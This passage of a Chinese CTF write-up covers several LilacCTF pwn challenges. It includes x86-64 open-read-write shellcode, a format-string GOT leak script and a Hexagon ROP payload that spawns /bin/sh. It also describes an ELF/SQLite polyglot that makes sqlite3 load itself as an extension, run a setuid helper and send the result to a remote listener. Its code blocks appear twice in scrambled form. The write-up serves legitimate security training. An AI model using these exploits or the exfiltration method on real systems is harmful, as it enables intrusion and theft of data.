然后以页为单位向下扫描 ELF 头。
判断条件是页首的魔数 0x7f 45 4c 46 。
扫到魔数所在页就得到 libc base。

有了 base 就能在 libc 的可执行段里找 syscall ret gadget。
我只在 RX 段附近扫描，避免在 rodata 里误命中相同字节序列。
找到 gadget 后用 call gadget 完成系统调用。
gadget 的字节序列是 0x0f 0x05 0xc3 。
为了降低误命中概率，我会从 text 段附近开始扫，
而不是在整段映射里盲扫。
确定 gadget 落在可执行段后，
它就可以稳定补齐系统调用原语。
这样就能在 stage1 中直接做 mprotect 与 read，
把二阶段读入并跳转，后续仍按 ORW 读出 LilacCTF{...} 。

这条路线依赖 FS base 指向真实 TLS。
revenge 版显式把 FS base 清零，
因此读取到的值不再是 libc 指针，这条路线自然失效。

二阶段 ORW 的核心汇编如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 31 32 33 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30

31

32

33
```

| from pwn import asm , context def build_stage2 ( read_len ): context . clear ( arch = 'amd64' , os = 'linux' ) sc = asm ( r """ sub rsp, 0x800 xor eax, eax mov rbx, 0x0067616c662f push rbx mov rdi, rsp xor esi, esi mov al, 2 syscall mov rdi, rax mov rsi, rsp mov edx, 0x200 xor eax, eax syscall mov edx, eax mov eax, 1 mov edi, 1 syscall xor edi, edi mov eax, 60 syscall """ ) return sc . ljust ( read_len , b " \x90 " ) |

```
from
 
pwn
 
import
 
asm
,
 
context

def
 
build_stage2
(
read_len
):

 
context
.
clear
(
arch
=
'amd64'
,
 
os
=
'linux'
)

 
sc
 
=
 
asm
(

 
r
"""

 sub rsp, 0x800

 xor eax, eax

 mov rbx, 0x0067616c662f

 push rbx

 mov rdi, rsp

 xor esi, esi

 mov al, 2

 syscall

 mov rdi, rax

 mov rsi, rsp

 mov edx, 0x200

 xor eax, eax

 syscall

 mov edx, eax

 mov eax, 1

 mov edi, 1

 syscall

 xor edi, edi

 mov eax, 60

 syscall

 """

 
)

 
return
 
sc
.
ljust
(
read_len
,
 
b
"
\x90
"
)
```

来源：主： 部分writeup/pwn部分.md ；补： pwn/bytezoo/bytezoo.md 、 pwn/bytezoo/solve_warmup_expected.py 、 pwn/bytezoo/solve_warmup_fs_syscall.py 、 pwn/bytezoo/bytezoo_tools.py

### bytezoo-revenge

题目概览：复仇版保留两页映射与页尾 syscall 的骨架，
移除了 warmup 的字节频次校验，并清理 FS base 与调整 seccomp。
利用不再需要多段跳板，主线回到单阶段 ORW。

#### 程序骨架复盘

复仇版的主体流程和 warmup 很接近。
它仍然 mmap 两页内存。
一页做 code，初始 RWX。
一页做 stack，初始 RW。
code 页在读入前会被填充为 0x90，并在页尾写入 syscall 。
随后 read 把 0xffe 字节写到 code 起始处。
之后 mprotect 把 code 页改为 RX，再切栈并跳转执行。

这一版最明显的变化是删除了频次校验。
所以 payload 里可以直接写 syscall ，
不需要再依赖页尾的那两字节来凑系统调用原语。

附件是 revenge.zip ，采用 AES 加密。
密码来自 warmup 的提交结果，整理版只用占位 LilacCTF{...} 表示。
解包后核心文件在 pwn/bytezoo/revenge/Given_to_players/ ，
同目录带了 libc.so.6 与 ld-linux-x86-64.so.2 ，用于复刻线上加载器行为。

#### 解包与本地环境

压缩包使用 AES 加密，系统 unzip 在部分环境下无法解。
我使用 7z 解包并得到 Given_to_players 目录。
目录里有题目程序 pwn ，
以及配套的 libc 和 ld。
同目录还带了 libseccomp 与启动脚本，
用来说明线上运行方式与 seccomp 配置。

和 warmup 的差异对利用有三个直接影响。
其一是移除频次校验，payload 内可以直接出现 syscall 。
其二是 FS base 被清零，TLS 泄露 libc 的路线被硬性切断。
其三是 seccomp 侧重点更偏向禁 exec，ORW 反而更稳定。

清理 FS base 是最关键的差异之一。
程序会显式执行 wrfsbase 0。
因此任何 fs 相关读都会落到接近 0 的地址，
warmup 里依赖 TLS 泄露 libc 的路线被彻底切断。

提交版闭环思路很直接。
在 code 页放一段 ORW shellcode，
先 open 目标文件，再 read 到栈内 buffer，最后 write 到标准输出。
程序把 code 页改成 RX 只影响自修改，不影响执行系统调用与使用栈缓冲区。

本题最容易踩的坑来自一页栈限制。
新栈只有一页 0x1000，且初始 rsp 接近页尾。
如果把 read 的 buffer 放在 rsp 附近，很容易跨页导致输出截断或异常。
因此 shellcode 开头先下移 rsp，再把 buffer 放到页内区域会更稳。

本地验证时，优先用附件自带的 ld 与 libc 启动，减少环境差异。
远端若输出只有很短一截，通常是 buffer 跨页或 read 长度过大。
本地跑时建议使用附件自带的 ld 和 libc 启动，
这样 glibc 版本一致，行为更接近远端。
远端脚本 pwn/bytezoo/solve_revenge.py 支持传 HOST 与 PORT，
输出统一按 LilacCTF{...} 占位展示。

本题对输入长度也有硬上限。
read 只读 0xffe 字节，因此 payload 需要一次性完整落在这段长度内。
如果想复刻线上加载器行为，可以直接用附件自带的 ld 执行二进制，
这一点在排查本地运行即退出时尤其有用。

ORW shellcode 的核心汇编如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 19 20 21 22 23 24 25 26 27 28 29 30 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18

19

20

21

22

23

24

25

26

27

28

29

30
```

| from pwn import asm , context def build_orw_shellcode (): context . clear ( arch = 'amd64' , os = 'linux' ) return asm ( r """ xor eax, eax push rax mov rbx, 0x0067616c662f push rbx mov rdi, rsp xor esi, esi xor edx, edx mov eax, 2 syscall mov edi, eax sub rsp, 0x800 mov rsi, rsp mov edx, 0x800 xor eax, eax syscall mov edx, eax mov edi, 1 mov rsi, rsp mov eax, 1 syscall """ ) |

```
from
 
pwn
 
import
 
asm
,
 
context

def
 
build_orw_shellcode
():

 
context
.
clear
(
arch
=
'amd64'
,
 
os
=
'linux'
)

 
return
 
asm
(

 
r
"""

 xor eax, eax

 push rax

 mov rbx, 0x0067616c662f

 push rbx

 mov rdi, rsp

 xor esi, esi

 xor edx, edx

 mov eax, 2

 syscall

 mov edi, eax

 sub rsp, 0x800

 mov rsi, rsp

 mov edx, 0x800

 xor eax, eax

 syscall

 mov edx, eax

 mov edi, 1

 mov rsi, rsp

 mov eax, 1

 syscall

 """

 
)
```

来源： pwn/bytezoo/bytezoo-revenge.md 、 pwn/bytezoo/solve_revenge.py

### Chuantongxiangyan

题目概览：服务端循环提示输入，每轮只接收 16 字节。输入被作为格式化串使用，存在典型格式化字符串原语。最终目标是劫持控制流并读取 flag。

#### 题目约束

每轮只有 16 字节，无法一次性完成泄露与写入，利用必须拆成多轮。
服务端回显长度也受限，很多泄露只能按字节或按小段拼起来。
因此核心工作变成两件事。
一是把参数位置对齐到可控地址。
二是把读写原语做成可重复叠加的闭环。

#### 信息泄露

PIE 基址通过 %p 泄露一个位于 bss 的输出缓冲区地址来回推，
再减去固定偏移得到基址。
栈地址也用 %p 泄露，用于后续放置参数与稳定定位。

libc 基址通过 %s 去读 GOT 表项。
把目标地址拼在输入末尾，再用位置参数把它当作指针解引用，
例如读 read 或 write 的真实地址，再减符号偏移得到 libc base。
遇到 0 字节截断时，脚本改为逐字节读取，
把地址逐次加一，只取回显的首字节，
回显为空就视为 0，从而拼出完整的 8 bytes 指针。 pwn/Chuantongxiangyan/solve.py 里也保留了参数枚举模式，
用来核对不同实例下的位置参数映射。

#### 写入与控制流

控制流劫持通过 %n 家族完成，常用 %hhn 与 %hn 做分段写。
由于每轮输入很短，写入会被拆成多轮，
先把低字节写到位，再逐步补齐高字节。
落点通常选 GOT 或返回路径，目标可以是 system 或 one_gadget。

本题环境里 snprintf 会在栈上使用一份 FILE 结构体。
通过格式化字符串把该结构体的写指针字段改到 exit 的 GOT，
可以把一次输出副作用变成一次可控字节写入加一次写零字节，
用于更稳地逐步改写 GOT。

#### 内存布局

利用中涉及三块稳定区域，脚本按这个结构去对齐与回收。

| 1 2 3 4 5 6 7 8 9 |

```
1

2

3

4

5

6

7

8

9
```

| ELF 映像 .got read, write, exit bss 输出缓冲区 用于泄露 PIE 相关地址 stack 格式化参数区 位置参数与拼接地址在这里对齐 snprintf 相关 FILE 结构体字段可被间接污染 |

```
ELF 映像

 .got read, write, exit

bss

 输出缓冲区 用于泄露 PIE 相关地址

stack

 格式化参数区 位置参数与拼接地址在这里对齐

 snprintf 相关 FILE 结构体字段可被间接污染
```

复现时建议先把泄露链路跑通，再进入写入阶段。
完整利用主线与偏移校准以 部分writeup/pwn部分.md 的多轮脚本为准。

泄露与计算基址的核心片段如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13
```

| from pwn import p64 , u64 def leak_qword ( io , addr ): io . send ( b "%5$sBBBB" + p64 ( addr )) data = io . recvuntil ( b "BBBB" , drop = True ) return u64 ( data . ljust ( 8 , b " \x00 " )) pie_base = leak_pie ( io ) # %1$p read_got = pie_base + 0x4018 read_addr = leak_qword ( io , read_got ) libc_base = read_addr - 0x114840 system_addr = libc_base + 0x50D70 |

```
from
 
pwn
 
import
 
p64
,
 
u64

def
 
leak_qword
(
io
,
 
addr
):

 
io
.
send
(
b
"%5$sBBBB"
 
+
 
p64
(
addr
))

 
data
 
=
 
io
.
recvuntil
(
b
"BBBB"
,
 
drop
=
True
)

 
return
 
u64
(
data
.
ljust
(
8
,
 
b
"
\x00
"
))

pie_base
 
=
 
leak_pie
(
io
)
 
# %1$p

read_got
 
=
 
pie_base
 
+
 
0x4018

read_addr
 
=
 
leak_qword
(
io
,
 
read_got
)

libc_base
 
=
 
read_addr
 
-
 
0x114840

system_addr
 
=
 
libc_base
 
+
 
0x50D70
```

来源：主： 部分writeup/pwn部分.md ；补： pwn/Chuantongxiangyan/solve.py 、 pwn/Chuantongxiangyan/hook_snprintf_trampoline.c

### Elk

该题目涉及未公开漏洞细节，暂时下线，等待官方修复后再补充。

### trustSQL-plus

题目概览：只能上传一个 SQLite 文件。服务端在 chroot 内固定执行 sqlite3 /db.sqlite "SELECT * FROM vuln;" ，同时丢弃 stdout 与 stderr。对我们而言等价于只有一次固定查询触发点，而且没有回显通道，因此必须让查询本身产生带外效果。

提交版主线只保留可复现闭环所需的信息。
上传文件做成单文件 polyglot，文件头是 ELF 共享库，文件尾是追加的 SQLite 数据库。
查询时利用 FTS4 的 uncompress 机制触发 load_extension ，让 sqlite3 把同一个文件当作扩展加载。
扩展初始化阶段调用 /chall/readflag 拿到内容，再通过回连把结果带出。

#### 服务端协议与环境

服务端交互可以按三段理解。
第一段是 PoW，服务端给 prefix 与 suffix，要求找到 nonce 使得 sha256(prefix + nonce) 的十六进制尾部等于 suffix。
当 suffix 长度为 6 个十六进制字符时，命中概率为

第二段是上传，PoW 通过后发送 8 字节大端长度与文件内容，落盘为 chroot 根目录的 /db.sqlite 。
第三段是执行，服务端以低权限在 chroot 内运行固定命令，并设置整体超时，超时会杀进程组。

关键配置的数量不多，但每项都会直接影响闭环稳定性。
最大上传约 16 MiB，polyglot 体积要受控。
PoW 的 suffix 长度为 6 个十六进制字符，预期枚举量约为 $2^{24}$。
PoW 超时约 2 分钟，爆破逻辑需要尽量少做十六进制编码与字符串拼接。
上传超时约 2 分钟，文件生成应提前完成再连接远端。
sqlite3 超时约 120 秒，触发逻辑需要快速完成。
运行 uid 与 gid 是 65534，sqlite3 自身是低权限，读 flag 需要借助 /chall/readflag 。

#### chroot 结构与权限

上传文件在 chroot 根目录下名为 /db.sqlite ，这是唯一可控入口。
题目目录被拷贝为 /chall ，其中包含 sqlite3 与 readflag 。 readflag 为 setuid root，而 flag 对普通用户不可读，所以一旦能执行任意代码，最稳的取旗方式就是直接调用 readflag 。
sqlite3 进程以低权限运行，因此不期待直接读取 /chall/flag 成功。

路径要点可以按几行记。 /db.sqlite 上传文件入口。 /chall/sqlite3 sqlite3 CLI。 /chall/readflag setuid 读取入口。 /chall/flag root only。 /bin/sh 基础工具。

#### 动态库与依赖策略

服务端只拷贝少量基础工具 ls cat sh 。
动态库以 libc 为主，常见的 C++ 运行库往往缺失，加载扩展失败时又没有回显可以看，因此扩展应尽量用 C 编写并只依赖 libc。

chroot 内常见的基础库路径可以按清单对照。 /lib/x86_64-linux-gnu/libc.so.6 libc。 /lib/x86_64-linux-gnu/libm.so.6 libm。 /lib/x86_64-linux-gnu/libz.so.1 libz。 /lib64/ld-linux-x86-64.so.2 loader。 /lib/x86_64-linux-gnu/libtinfo.so.6 terminfo。 /lib/x86_64-linux-gnu/libselinux.so.1 selinux。 /lib/x86_64-linux-gnu/libpcre2-8.so.0 pcre2。

#### PoW 与上传实现

pwn/trustSQL-plus/trustSQL-plus/trustSQL-plus/solve.py 会解析 banner 里的 prefix 与 suffix，并爆破 nonce。
为提高吞吐，suffix 长度为偶数时直接比较 digest 尾部字节串，suffix 长度为奇数时用 bitmask 只比较末尾半字节。
排障时先确认 suffix 的大小写处理，再确认比较目标是尾部而不是全体。
PoW 通过后按协议发送 8 字节大端长度与文件内容即可。
文件落盘为 /db.sqlite ，随后服务端直接执行固定 SQL。

#### 固定执行模型

sqlite3 在 chroot 后执行，工作目录是 / 。
stdout 与 stderr 都重定向到 discard，所以查询结果与报错都不会回传。
服务端启用进程组并设置整体超时，超时会 kill 整个进程组，因此触发链必须在时限内完成。
这也是为什么必须走带外网络，或写出后续可读文件，但本题不存在二次读取接口，因此最终采用回连。

#### SQLite 约束与失败路线

本题 sqlite3 是官方 tools build。
默认 trusted_schema 为 0。
默认 defensive 为 1。
这意味着来自数据库文件的 schema 不被信任，很多带副作用的能力即使存在也无法在 schema 展开时被执行。

tools build 启动时会初始化多个扩展。
fileio 会提供 readfile 与 writefile 这类函数名。
fts3 与 fts4 会被初始化，因此后续可以依赖 FTS4 的运行时行为。
函数名能在本地看到，不等价于能在 schema 表达式里间接调用。

DIRECTONLY 是最关键的限制。 load_extension 属于 DIRECTONLY。 readfile 属于 DIRECTONLY。 writefile 属于 DIRECTONLY。
本地可以用 pragma_function_list 验证，flags 会包含 0x80000 。
远端无 stdout 与 stderr，核对只能在本地容器完成。

因此 view 与 trigger 路线会整体失效。
服务端固定执行 SELECT * FROM vuln; ，我们只能把副作用塞进 vuln 的定义。
只要 vuln 由 view 或 trigger 展开，函数调用就属于来自 DDL 的表达式。
来自 DDL 的表达式会触发 unsafe use 检查。
一旦命中 DIRECTONLY 或 UNSAFE 标记，就会被拒绝执行。

常见失败形态可以按现象记。
view 内调用 load_extension 会被 DIRECTONLY 拦截。
view 内调用 writefile 会被 DIRECTONLY 拦截。
trigger 间接调用同样属于 schema 表达式，因此也会失败。
sqlite_master 注入 TEMP view 在新版会被净化并回落到 main schema，因此仍会失败。
写文件读回也不可行，因为服务端没有后续读取接口。

make_db.py 里不同策略也能印证这一点。
plain 策略只是普通表 vuln，没有副作用。
view 策略会被 DIRECTONLY 拦截。
sqlite_master_temp_view 策略在新版会净化后仍失败。
appendvfs_fts4 策略可以触发扩展加载，是最终可用路线。

仓库里留下的中间产物用于对照排障。 pwn/trustSQL-plus/view_fail.sqlite 对应 view 策略失败样例。 pwn/trustSQL-plus/temp_fail.sqlite 对应 sqlite_master 注入策略失败样例。 pwn/trustSQL-plus/exploit_remote.sqlite 用于记录最终可用构造。

突破口选择很明确。
固定触发点只有 SELECT * FROM vuln; 。
副作用必须发生在读取过程中。
副作用不能依赖不可信 schema 的表达式求值。

#### 本地验证清单

远端把 stdout 与 stderr 都丢弃，所以调试必须先在本地做。
我先确认 PRAGMA trusted_schema 为 0， PRAGMA defensive 为 1。
这意味着数据库文件里的 schema 表达式默认不被信任，副作用路线会被挡。

再看 pragma_function_list ， load_extension readfile writefile 的 flags 含 0x80000 。
这对应 DIRECTONLY，因此它们不能从 view trigger 生成列索引表达式里被调用。
把 load_extension 写进 view 会在 prepare 阶段直接报 unsafe use。
往 sqlite_master 注入 TEMP view 也会被净化回 main schema，仍然会命中同一拦截。

make_db.py 的策略分支用于做对照。
plain 用于确认上传与打开流程。
view 与 sqlite_master_temp_view 用于复现失败路线。
appendvfs_fts4 用于生成最终可用的 polyglot 文件。

#### FTS4 uncompress 触发扩展加载

FTS3 与 FTS4 支持为列指定 compress 与 uncompress 的函数名。
当查询需要返回内容列时，FTS 会在内部动态准备一条读取内容表的语句。
这条语句由引擎代码生成。
它不是数据库文件里持久化的 view 或 trigger 表达式。
因此不会走 DIRECTONLY 的 schema 拦截路径。

这一点可以用一句话抓住本质。
限制拦的是来自 DDL 的表达式。
FTS4 触发的是引擎在运行时生成的查询语句。

FTS4 的调用形态也很关键。
uncompress 函数在取出内容列时被调用。
我们只需要让内容列的值本身可控。
因此插入一行内容即可触发一次 load_extension。

把固定 SELECT 变成扩展加载的做法是。
把 vuln 建为 FTS4 虚表。
让 uncompress 指向 load_extension 。
在 vuln 内插入一行数据，把被解压字段内容设置为 /db.sqlite 。
sqlite3 执行 SELECT * FROM vuln; 时会触发 uncompress，从而调用 load_extension 加载同一份上传文件。

compress 也需要一并指定。
仓库选用 compress=trim ，原因是 trim 是内置函数且不带 DIRECTONLY。
这样 FTS4 在写入与读取内容列时都会走到 compress 与 uncompress 的路径。

最小 SQL 可以按两句理解。
第一句创建虚表 vuln。
第二句插入一行触发数据。
这一行的内容列值就是扩展加载路径。

触发链路还有两个需要提前考虑的细节。
第一是触发次数。
FTS4 在查询时可能会多次读取内容列。
因此扩展 init 侧最好做幂等，避免重复回连导致阻塞。

第二是失败时的退出速度。
服务端有整体超时并会 kill 进程组。
connect 失败应快速返回，不要做长时间重试。
readflag 失败也应直接返回，避免在 popen 或 fread 上卡死。

load_extension 的路径解析也要保持确定性。
把路径写成 /db.sqlite 可以避开工作目录差异。
把触发行写成固定 rowid 可以减少 FTS 内部计划的分歧。

路径写 /db.sqlite 而不是 db.sqlite 的原因很直接。
sqlite3 的工作目录是 / 。
相对路径在不同实现与配置下容易产生歧义。
直接用绝对路径能减少环境差异带来的误判。

FTS4 表设计的要点可以按四行对照。
虚表类型选择 FTS4。
表名必须是 vuln 。
uncompress 选择 load_extension 。
数据内容写 /db.sqlite 。

#### 单文件 polyglot

服务端只允许上传一个文件。
传统路线是先写出一个 .so 再调用 load_extension 加载，但写文件能力被 DIRECTONLY 卡死。
因此必须把 .so 与数据库塞进同一份上传文件。

appendvfs 与 sqlite3 的追加能力就是关键。
sqlite3 tools build 支持把一个 SQLite 数据库追加到任意文件末尾。
追加后的文件尾部包含一份完整 SQLite 数据库。
sqlite3 打开该文件时会以 appendvfs 方式识别并读取尾部数据库。
同一文件的开头仍是 ELF 共享库。
动态加载器会从 ELF 头解析并忽略尾部追加数据。
这样同一份文件既能被 sqlite3 当作数据库，也能被 load_extension 当作扩展。

polyglot 结构可以按两段记。
文件头是 ELF 共享库。
文件尾是追加的 SQLite 数据库。

这一段结构能同时满足两个解析器。
sqlite3 只关心尾部追加的数据库页。
动态加载器只关心 ELF 头与 program header 指向的段。
尾部追加数据不在 ELF 记录的段范围内，因此会被忽略。

追加阶段使用 sqlite3 CLI 的 -append 。
它会在输出文件尾部写入一份可被识别的 appendvfs 数据库。
这一动作不会破坏文件头部的 ELF 结构。
因此同一个文件可以被 file 识别为 shared object。
也可以被 sqlite3 打开并读取 .tables 与 .schema 。

appendvfs 的识别依赖一个很直观的信号。
文件末尾会出现固定 marker 字符串 Start-Of-SQLite3- 。
这是 sqlite3 CLI 在探测文件类型时用来判定追加数据库的依据之一。
如果 marker 不存在或被写坏，sqlite3 会把文件当作普通输入处理，
轻则打不开，重则会把文件头当作数据库页读取，导致后续链路直接断掉。

排障时我会先确认两件事。
其一是 ELF 头仍然完整， file 能识别为共享库。
其二是 marker 仍在末尾，说明 -append 确实完成了追加写入。
两者同时满足时，才继续去看 FTS4 表与触发行是否写对。
本地验证时建议使用题目同款 sqlite3 tools build。
不同发行版自带 sqlite3 的编译选项差异很大，
尤其是是否支持 -append 以及 appendvfs 的探测逻辑。

仓库脚本如何生成 polyglot。 pwn/trustSQL-plus/trustSQL-plus/trustSQL-plus/make_db.py 的 appendvfs_fts4 策略先写入 .so 字节。
随后调用 sqlite3 CLI 的 -append 把数据库结构与数据追加到同一文件末尾。
追加阶段会创建 FTS4 表 vuln 并插入触发行。

本地验证建议按三个信号。
查看文件头可以用 file exploit.sqlite ，应显示 shared object。
查看表存在可以用 sqlite3 exploit.sqlite ".tables" ，应出现 vuln 。
验证触发链可以用 sqlite3 exploit.sqlite "SELECT * FROM vuln;" ，应走到 FTS4 的 uncompress 路径。
sqlite3 无法打开时优先怀疑追加段未正确写入。
sqlite3 能打开但无触发时优先怀疑 FTS4 表或触发行未正确创建。

#### 扩展 payload

扩展入口是 sqlite3_extension_init 。
初始化阶段运行 /chall/readflag 获取输出文本。
随后建立网络连接并发送读取结果。
远端没有 stderr 回传，所以扩展应尽量减少依赖与复杂错误分支。

扩展代码放在 init 里执行有两个好处。
不依赖后续 SQL 再调用某个自定义函数。
只要 load_extension 成功，init 一定会执行。
这非常适合只有一次固定查询触发点的题。

由于回显被丢弃，闭环信号只能来自带外通道。
为了区分加载失败与网络不通，扩展里可以先发一个短 marker，
再发 readflag 的输出或错误摘要。
这样即使 readflag 失败，也能从监听端看出扩展是否被执行到。

FTS4 触发次数也需要控制预期。
一次 SELECT * FROM vuln; 可能触发多次 uncompress，
扩展 init 也可能被重复加载。
因此扩展里最好做一次性保护，避免重复执行导致阻塞或耗时超标。

payload_ext.c 的调用序列可以按步骤记。
执行 readflag 可以用 popen 。
解析地址用 getaddrinfo 。
建立连接用 socket 与 connect 。
发送数据用 send 。
清理资源用 close 。

编译扩展时注意点。
目标必须是 linux amd64 的共享库。
建议用 gcc -shared -fPIC ，避免引入额外动态依赖。
回连地址与端口用编译宏传入，整理版不写死具体值。

回连实现建议做两点收敛。
回连地址用 HOST 占位，在编译时用宏替换。
回连端口用 PORT 占位，在编译时用宏替换。
默认值建议用 localhost ，便于本地验证。
扩展内尽量不要调用缺库的功能，避免静默加载失败。

脚本与文件分工可以按四行记。 pwn/trustSQL-plus/QWB2025_trustSQL_plus.md 负责解释 DIRECTONLY 与绕过点。 pwn/trustSQL-plus/trustSQL-plus/trustSQL-plus/payload_ext.c 负责扩展 payload 与回连发送。 pwn/trustSQL-plus/trustSQL-plus/trustSQL-plus/make_db.py 负责生成 polyglot 文件。 pwn/trustSQL-plus/trustSQL-plus/trustSQL-plus/solve.py 负责 PoW 与上传协议。

#### 复现与排障

上传与触发流程很短。
用 make_db.py 生成 polyglot 文件。
用 solve.py 完成 PoW 并上传。
等待服务端运行固定 SELECT 触发扩展加载。
监听端接收回连并得到 LilacCTF{...} 。

本地复刻建议先做。
用 pwn/trustSQL-plus/trustSQL-plus/Dockerfile 起本地服务。
先验证 polyglot 能被 sqlite3 打开并看到 vuln 。
再验证固定 SELECT 能触发扩展加载。
最后再接入 solve.py 走完整协议链路。

本地监听建议先用最简单的 TCP 监听。
先验证能收到任意固定字符串。
再把 readflag 输出带出，确认 setuid 调用链路正常。
监听工具选型也会影响排障效率。
nc 适合快速确认连通性。
socat 更适合多连接与多次触发的场景。
若一次触发会建立多次连接，监听端应支持 fork 模式。

回连地址建议尽量减少不确定性。
优先使用可直接解析的主机名占位 HOST 。
避免依赖环境内的自定义解析配置。
连接失败时优先缩短 connect 超时，避免拖到服务端全局超时。

排障现象可以按三类分。
回连没有到达时先确认扩展能被 load_extension 正常加载。
回连没有到达时再检查扩展是否依赖 chroot 内不存在的动态库。
触发不发生时检查 vuln 是否确实为 FTS4，以及是否插入触发行。
触发发生但无数据时检查 readflag 路径与权限位是否在 chroot 内生效。
需要缩短执行时间时减少调试输出与网络重试次数。

更细的排障顺序建议按因果链走。
先确认 SELECT * FROM vuln; 能读到内容列。
再确认 uncompress 会被调用。
再确认 load_extension 能加载同一文件头部的 ELF。
最后确认扩展 init 能执行并成功回连。

脱敏说明。
远端地址与回连地址不写入本文。
最终 flag 统一写为 LilacCTF{...} 。
具体参数以 solve.py 与编译宏为准。

PoW 与上传阶段的关键片段如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 17 18 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16

17

18
```

| import hashlib import struct def solve_pow ( prefix_hex , suffix_hex ): prefix = prefix_hex . encode () target = int ( suffix_hex , 16 ) need_bytes = ( len ( suffix_hex ) + 1 ) // 2 mask = ( 1 << ( 4 * len ( suffix_hex ))) - 1 nonce = 0 while True : d = hashlib . sha256 ( prefix + str ( nonce ) . encode ()) . digest () tail = int . from_bytes ( d [ - need_bytes :], 'big' ) & mask if tail == target : return str ( nonce ) nonce += 1 sock . sendall ( struct . pack ( '>Q' , len ( db ))) sock . sendall ( db ) |

```
import
 
hashlib

import
 
struct

def
 
solve_pow
(
prefix_hex
,
 
suffix_hex
):

 
prefix
 
=
 
prefix_hex
.
encode
()

 
target
 
=
 
int
(
suffix_hex
,
 
16
)

 
need_bytes
 
=
 
(
len
(
suffix_hex
)
 
+
 
1
)
 
//
 
2

 
mask
 
=
 
(
1
 
<<
 
(
4
 
*
 
len
(
suffix_hex
)))
 
-
 
1

 
nonce
 
=
 
0

 
while
 
True
:

 
d
 
=
 
hashlib
.
sha256
(
prefix
 
+
 
str
(
nonce
)
.
encode
())
.
digest
()

 
tail
 
=
 
int
.
from_bytes
(
d
[
-
need_bytes
:],
 
'big'
)
 
&
 
mask

 
if
 
tail
 
==
 
target
:

 
return
 
str
(
nonce
)

 
nonce
 
+=
 
1

sock
.
sendall
(
struct
.
pack
(
'>Q'
,
 
len
(
db
)))

sock
.
sendall
(
db
)
```

来源： pwn/trustSQL-plus/QWB2025_trustSQL_plus.md 、 pwn/trustSQL-plus/trustSQL-plus/trustSQL-plus/make_db.py 、 pwn/trustSQL-plus/trustSQL-plus/trustSQL-plus/payload_ext.c 、 pwn/trustSQL-plus/trustSQL-plus/trustSQL-plus/solve.py

### Gate-Way

题目概览：Hexagon 架构 Linux 程序，菜单式管理服务记录。材料给出的主线是一次可控溢出覆盖返回路径，再借 dealloc_return 形态 gadget 做栈迁移，最后用 trap0 做系统调用闭环。

菜单包含新增服务与展示服务等选项。
新增服务时会读入一条服务描述字符串，字段包含地址、端口与服务名，内部再拼接复制到固定长度缓冲区。
复制环节边界处理不严，导致可以覆盖到控制流相关数据，进而把返回路径改写到 gadget。

关键 gadget 只有两个。
set_args 负责从栈上按固定布局取出 r16 到 r19，然后走 dealloc_return 。
trap0 负责把 r16 到 r19 搬到调用约定寄存器并触发 trap0 ，等价于执行一次系统调用。

寄存器语义可以按最小闭环记。
r16 是第一个参数指针，常用来指向 payload 尾部的字符串。
r17 与 r18 分别是第二与第三个参数指针，可以置零或指向 argv 与 envp。
r19 是系统调用编号，选择 execve 或 ORW 对应编号即可。

栈迁移的核心是让 set_args 从我们控制的内存里取参数。
溢出阶段把返回地址改写为 set_args，同时让栈指针落到输入缓冲区内部。 dealloc_return 之后的取值会按我们布置的顺序装载 r16 到 r19，再跳到 trap0。

payload 布局可以按内存图对照脚本偏移。

| 1 2 3 4 5 6 7 8 9 10 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10
```

| 输入缓冲区起始 padding 到覆盖点 新栈指针值 下一跳 set_args r16 r17 r18 r19 下一跳 trap0 /bin/sh 结尾零字节 |

```
输入缓冲区起始

 padding 到覆盖点

 新栈指针值

 下一跳 set_args

 r16

 r17

 r18

 r19

 下一跳 trap0

 /bin/sh 结尾零字节
```

系统调用闭环有两种选法。
execve 直接执行 /bin/sh 进入交互。
若远端交互不稳定，可以把 r19 换成 open read write 的编号，参数改成目标路径与缓冲区指针，走 ORW 输出到标准输出。

当前材料缺可运行附件，无法核对偏移与系统调用编号表，提交版只保留利用结构与复验要点，复现时以实际二进制为准。
payload 布局的关键片段如下。

| 1 2 3 4 5 6 7 8 9 10 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10
```

| from pwn import p32 set_args = 0x000217E4 trap0 = 0x000214F4 stack_addr = leak_stack () payload = b "SERVICE" . ljust ( 104 , b "a" ) payload += p32 ( stack_addr + 5 * 4 ) + p32 ( set_args ) payload += p32 ( 0 ) + p32 ( 221 ) + p32 ( stack_addr + 7 * 4 ) + p32 ( 0 ) payload += p32 ( trap0 ) + b "/bin/sh \x00 " |

```
from
 
pwn
 
import
 
p32

set_args
 
=
 
0x000217E4

trap0
 
=
 
0x000214F4

stack_addr
 
=
 
leak_stack
()

payload
 
=
 
b
"SERVICE"
.
ljust
(
104
,
 
b
"a"
)

payload
 
+=
 
p32
(
stack_addr
 
+
 
5
 
*
 
4
)
 
+
 
p32
(
set_args
)

payload
 
+=
 
p32
(
0
)
 
+
 
p32
(
221
)
 
+
 
p32
(
stack_addr
 
+
 
7
 
*
 
4
)
 
+
 
p32
(
0
)

payload
 
+=
 
p32
(
trap0
)
 
+
 
b
"/bin/sh
\x00
"
```

来源：主： 部分writeup/LilacCTF2026 writeup by Arr3stY0u.md ；补： 部分writeup/pwn部分.md

### na1vm

题目概览：自定义 VM 指令解释器，提供指令录入与执行两步交互。材料描述在 case 0 的写内存指令里存在三字节溢出，可以造成一次越界写。利用从这一次越界写开始，先做程序基址泄露与 libc 泄露，再构造任意写并通过 glibc IO 相关技巧接管控制流。

交互模型很固定。
选项一录入一条 VM 指令，输入 opcode 与一个打包后的整数参数。
选项二执行当前指令序列，逐条打印执行结果，输出是十进制整数，需要脚本兼容不同长度的数字。

参数整数的位域布局是后续构造的基础。
低 32 bit 是 val。
中间 16 bit 是 idx。
高位保存 reg1 与 reg2，用于选择寄存器或寻址模式。

漏洞点在写边界与写宽度不一致。
case 0 对 idx 做了范围限制，但实际执行的是 4 字节写。
